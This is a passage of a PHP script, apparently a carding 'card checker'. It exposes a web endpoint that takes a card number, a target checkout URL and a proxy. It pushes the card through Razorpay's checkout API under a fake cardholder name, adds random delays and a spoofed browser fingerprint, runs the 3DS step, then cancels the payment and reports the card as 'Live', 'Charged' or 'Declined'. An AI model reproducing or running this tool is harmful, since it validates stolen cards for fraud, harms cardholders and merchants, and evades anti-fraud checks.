                "card[cvv]" => $cvv,
                "card[name]" => $fakeName,
                "card[expiry_month]" => $mm,
                "card[expiry_year]" => $yy,
                "save" => "0",
                "billing_address[line1]" => $line1,
                "billing_address[line2]" => "",
                "billing_address[city]" => $city,
                "billing_address[state]" => $state,
                "billing_address[postal_code]" => $zipcode,
                "billing_address[country]" => "IN",
                "checkout_id" => $checkout_id
            ];

            if ($kyid) {
                $ajaxData["key_id"] = $kyid;
            }

            $crid = $cb["forex_charges"]["id"] ?? "";
            if ($crid) {
                $ajaxData["currency_request_id"] = $crid;
                $ajaxData["dcc_currency"] = ($cb["forex_charges"]["all_currencies"] ?? [])[0] ?? ($pageData["currency"] ?: "INR");
            }
            if ($shield_ctx) {
                $ajaxData["_[shield_context]"] = $shield_ctx;
            }

            $createParams = $this->qp([
                "key_id" => $kyid,
                "session_token" => $sessid,
                "keyless_header" => $kh
            ]);

            $this->randomDelay(400, 900);
            $response = $this->httpRequest("https://api.razorpay.com/v1/standard_checkout/payments/create/ajax?" . http_build_query($createParams), "POST", $ajaxHeaders, $ajaxData, array_merge($proxyKw, ["cookies" => $cookies]));

            $createErr = $this->tryParseError($response, "create/ajax");
            if ($createErr !== null) {
                $elapsed = round(microtime(true) - $t0, 2);
                $res = $this->formatResponse($cc, $createErr, $elapsed);
                if ($debug) $res["debug"] = $debugData;
                return $res;
            }

            $pay = $this->jsonResponse($response, "create/ajax");

            $payment_id = $pay["payment_id"] ?? $pay["id"] ?? null;
            if (!$payment_id) {
                $err = $pay["error"] ?? [];
                $result = $this->classify($err["description"] ?? "", $err["reason"] ?? $err["code"] ?? null);
                $elapsed = round(microtime(true) - $t0, 2);
                $res = $this->formatResponse($cc, $result, $elapsed);
                if ($debug) $res["debug"] = $debugData;
                return $res;
            }

            $pid_clean = explode("_", $payment_id)[1];
            $auth_url = $pay["request"]["url"] ?? "https://api.razorpay.com/pg_router/v1/payments/{$pid_clean}/authenticate";
            $h3ds = [
                "Content-Type" => "application/x-www-form-urlencoded",
                "User-Agent" => self::UA,
                "Accept" => self::ACCEPT_HTML,
                "Accept-Language" => self::ACCEPT_LANG,
                "Origin" => "https://checkout.razorpay.com",
                "Referer" => "https://checkout.razorpay.com/"
            ];

            $this->randomDelay(500, 1000);
            $this->httpRequest($auth_url, "POST", $h3ds, [], $proxyKw);
            usleep(1000000);

            $authData = [
                "browser[java_enabled]" => "false",
                "browser[javascript_enabled]" => "true",
                "browser[timezone_offset]" => "0",
                "browser[color_depth]" => "24",
                "browser[screen_width]" => "1920",
                "browser[screen_height]" => "1080",
                "browser[language]" => "en-US",
                "auth_step" => "3ds2Auth"
            ];
            $this->httpRequest("https://api.razorpay.com/pg_router/v1/payments/{$pid_clean}/authenticate", "POST", $h3ds, $authData, $proxyKw);

            $cancelParams = $this->qp([
                "key_id" => $kyid,
                "session_token" => $sessid,
                "keyless_header" => $kh
            ]);

            $cancelHeaders = array_merge($apiHeaders, [
                "Content-Type" => "application/x-www-form-urlencoded",
                "Referer" => $targetUrl
            ]);

            $this->randomDelay(300, 700);
            $response = $this->httpRequest("https://api.razorpay.com/v1/standard_checkout/payments/{$payment_id}/cancel?" . http_build_query($cancelParams), "GET", $cancelHeaders, null, array_merge($proxyKw, ["cookies" => $cookies]));

            $elapsed = round(microtime(true) - $t0, 2);
            if ($response["status"] === 200 && strpos($response["body"], "razorpay_payment_id") !== false) {
                $res = ["Card" => $cc, "Status" => "Charged", "Response" => "Charged " . ($amount / 100) . "₹", "Time" => $elapsed . "s"];
                if ($debug) $res["debug"] = $debugData;
                return $res;
            }

            $cancelData = json_decode($response["body"], true);
            if ($cancelData !== null && isset($cancelData["error"])) {
                $desc = $this->extractErrorDesc($cancelData);
                $reason = $cancelData["error"]["reason"] ?? $cancelData["error"]["code"] ?? null;
                $result = $this->classify($desc, $reason);
                $res = $this->formatResponse($cc, $result, $elapsed);
                if ($debug) $res["debug"] = $debugData;
                return $res;
            }

            $res = ["Card" => $cc, "Status" => "Error", "Response" => "Cancel request failed (HTTP " . $response["status"] . ")", "Time" => $elapsed . "s"];
            if ($debug) $res["debug"] = $debugData;
            return $res;

        } catch (Exception $e) {
            $elapsed = round(microtime(true) - $t0, 2);
            $res = ["Card" => $cc, "Status" => "Error", "Response" => $e->getMessage(), "Time" => $elapsed . "s"];
            if ($debug) $res["debug"] = $debugData;
            return $res;
        } finally {
            if (file_exists($cookieFile)) @unlink($cookieFile);
        }
    }

    private function formatResponse(string $cc, array $result, float $elapsed): array {
        $status = "Declined";
        if ($result["status"] === "charged") {
            $status = "Charged";
        } elseif ($result["approved"]) {
            $status = "Live";
        }
        return [
            "Card" => $cc,
            "Status" => $status,
            "Response" => $result["message"] . ($result["code"] && $result["code"] !== "unknown" ? " | " . $result["code"] : ""),
            "Time" => $elapsed . "s"
        ];
    }
}

header("Content-Type: application/json");

$url = $_GET["url"] ?? "";
$cc = $_GET["cc"] ?? "";
$proxy = $_GET["proxy"] ?? "";
$amount = isset($_GET["amount"]) ? (int)$_GET["amount"] : 100;
$debug = isset($_GET["debug"]) && $_GET["debug"] === "1";

if (!$url || !$cc) {
    http_response_code(400);
    echo json_encode(["error" => "Missing params: url and cc required. Optional: proxy, amount, debug"], JSON_PRETTY_PRINT);
    exit;
}

$checker = new RazorpayChecker();
$result = $checker->checkCard($url, $cc, $proxy, $amount, $debug);
echo json_encode($result, JSON_PRETTY_PRINT);
